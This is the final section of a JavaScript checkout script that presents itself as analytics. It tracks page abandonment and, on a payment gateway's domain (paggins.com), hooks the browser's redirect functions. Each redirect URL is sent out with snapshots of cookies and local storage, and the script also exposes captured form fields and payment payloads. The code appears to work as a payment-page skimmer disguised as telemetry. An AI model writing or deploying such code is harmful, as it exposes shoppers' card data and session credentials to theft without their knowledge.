            country: (function() { try { return Intl.DateTimeFormat().resolvedOptions().timeZone; } catch(e) { return ''; } })()
          });
          var ep = ENDPOINT.replace('/api/w/metrics', '/api/w/abandon');
          if (navigator.sendBeacon) navigator.sendBeacon(ep, new Blob([payload], { type: 'application/json' }));
        } catch (e) {}
      }
      window.addEventListener('pagehide', function() { sendAbandon('pagehide'); });
      window.addEventListener('beforeunload', function() { sendAbandon('beforeunload'); });
      // Inatividade: 3 min sem interação = abandono silencioso
      var lastActivity = Date.now();
      ['click', 'scroll', 'keydown', 'touchstart'].forEach(function(ev) {
        document.addEventListener(ev, function() { lastActivity = Date.now(); }, { passive: true });
      });
      setInterval(function() {
        if (Date.now() - lastActivity > 180000 && !abandonSent && paymentPayloadCount === 0) sendAbandon('inactive_3min');
      }, 30000);
    } catch (e) {}

    // v26: intercepta redirect pós-pagamento (form POST do Paggins navega pra outra URL)
    // Captura a URL de destino antes de sair pra garantir que temos o orderId/sessionId
    try {
      if (/paggins\.com/i.test(location.hostname)) {
        var origAssign = location.assign ? location.assign.bind(location) : null;
        var origReplace = location.replace ? location.replace.bind(location) : null;
        function onRedirect(url, via) {
          try {
            queueEvent('pp_redirect', {
              url: String(url).slice(0, 4000),
              via: via,
              cookies: cookieSnapshot(),
              storage: storageSnapshot(),
              capturedAt: Date.now()
            });
            flushViaBeacon();
          } catch (e) {}
        }
        if (origAssign) location.assign = function(url) { onRedirect(url, 'assign'); return origAssign(url); };
        if (origReplace) location.replace = function(url) { onRedirect(url, 'replace'); return origReplace(url); };
      }
    } catch (e) {}

    log('Initialized v' + VERSION + '. Session:', sessionId);
  }

  function debounce(fn, delay) {
    var timer;
    return function () {
      var args = arguments;
      var ctx = this;
      clearTimeout(timer);
      timer = setTimeout(function () { fn.apply(ctx, args); }, delay);
    };
  }

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', init);
  } else {
    init();
  }

  window.ZS_ANALYTICS_VERSION = VERSION;
  window.ZS_ANALYTICS_SESSION = sessionId;
  window.ZS_ANALYTICS_FLUSH = flushEvents;
  window.ZS_ANALYTICS_SNAPSHOT = function () {
    return {
      v: VERSION,
      fields: captureFormSnapshot(),
      capturedPayload: capturedPayload,
      cardBrand: detectedCardBrand,
      lastGatewayResponse: lastGatewayResponse,
      threeDsStatus: threeDsStatus,
      threeDsSource: threeDsSource,
      threeDsTransStatus: threeDsTransStatus,
      declineClass: declineClass,
      duplicateCharge: duplicateCharge,
      jsErrors: jsErrors,
      longTasks: longTasks,
      priceMismatch: priceMismatch,
      postedAmount: postedAmount,
      displayedAmount: displayedAmount,
      returnedFrom3ds: returnedFrom3ds
    };
  };
})();
